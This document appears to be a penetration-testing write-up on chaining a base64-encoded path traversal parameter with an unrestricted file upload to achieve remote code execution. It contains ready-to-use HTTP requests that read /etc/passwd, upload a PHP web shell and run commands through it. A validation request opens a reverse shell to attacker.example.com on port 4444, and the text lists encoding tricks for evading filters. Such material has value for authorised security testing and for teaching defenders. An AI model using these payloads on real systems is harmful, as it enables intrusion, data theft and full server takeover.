# Base64-Encoded Path Parameter Traversal Chained with File Upload to RCE

**Severity:** P1 — Remote Code Execution
**Class:** Path traversal via base64 param + unrestricted file upload

## Overview

Apps accepting file paths as base64-encoded params: encoding misleads devs/WAFs to overlook traversal — base64 is encoding, not encryption. Combined with unrestricted file upload → shell uploaded to non-web-accessible dir, traversal endpoint reaches and executes it.

## Indicators of Vulnerability

- Param accepts base64-like input (padding `=`, only `[A-Za-z0-9+/]`)
- Decoded value is file path (e.g., `/path/to/file.js`)
- App returns file contents in response
- Separate file upload endpoint without type/extension restrictions
- Upload response discloses server-side path

## Exploitation Methodology

1. Intercept requests, decode base64-like params to confirm file path.
2. Encode known-sensitive path in base64, substitute → confirm arbitrary file read.
3. Upload PHP shell via upload endpoint. Record disclosed upload path.
4. Encode full server-side shell path in base64, pass as traversal param → if endpoint uses `include`/`require`, shell runs.

## Example Requests

```
GET /page?frameManagerPath=L3BhdGgvdG8vZmlsZS5qcw== HTTP/1.1
Host: target.example.com
# Decode: L3BhdGgvdG8vZmlsZS5qcw== → /path/to/file.js
```

Confirm arbitrary file read:
```
# Encode /etc/passwd: L2V0Yy9wYXNzd2Q=
GET /page?frameManagerPath=L2V0Yy9wYXNzd2Q= HTTP/1.1
Host: target.example.com
```

Upload web shell:
```
POST /upload HTTP/1.1
Host: target.example.com
Content-Type: multipart/form-data; boundary=----Boundary

------Boundary
Content-Disposition: form-data; name="file"; filename="shell.php"
Content-Type: application/octet-stream

<?php system($_GET['cmd']); ?>
------Boundary--

# Response: {"status":"ok","path":"/wwwroot/uploads/shell.php"}
# Direct GET /wwwroot/uploads/shell.php returns 404 — not web-accessible
```

Reach shell through traversal:
```
# Encode /wwwroot/uploads/shell.php: L3d3d3Jvb3QvdXBsb2Fkcy9zaGVsbC5waHA=
GET /page?frameManagerPath=L3d3d3Jvb3QvdXBsb2Fkcy9zaGVsbC5waHA=&cmd=id HTTP/1.1
Host: target.example.com

# Response: uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

## Validation

```
GET /page?frameManagerPath=L2V0Yy9hcHAvY29uZmlnLnBocA==&cmd=cat+/etc/app/config.php HTTP/1.1
GET /page?frameManagerPath=L3d3d3Jvb3QvdXBsb2Fkcy9zaGVsbC5waHA=&cmd=bash+-i+>%26+/dev/tcp/attacker.example.com/4444+0>%261 HTTP/1.1
```

## Variations to Test

- URL-encoded traversal: `%2F..%2F..%2Fetc%2Fpasswd`
- Double URL-encoded: `%252F..%252F..%252Fetc%252Fpasswd`
- Base64 of traversal: `base64("../../etc/passwd")`
- Unicode/overlong: `%c0%af`
- Mixed: base64-encode path containing URL-encoded traversal

## Testing Checklist

- [ ] Find params with file paths or base64 blobs
- [ ] Decode base64 — if file path, test traversal
- [ ] Try `/etc/passwd` (Linux) or `C:\Windows\win.ini` (Windows)
- [ ] If upload exists: upload shell, reach via traversal
- [ ] Test if traversal endpoint executes (script include) or serves as-is
- [ ] Check upload restrictions: filename blocked but full path via traversal bypasses

## Key Takeaways

- Base64 is not security control — trivially reversible
- Params accepting encoded paths = traversal candidates regardless of encoding
- Traversal endpoint with `include`/`require` semantics = execution vector
- Upload-to-inaccessible-dir not sufficient when traversal exists
- Find file read + write primitives independently, assess combination
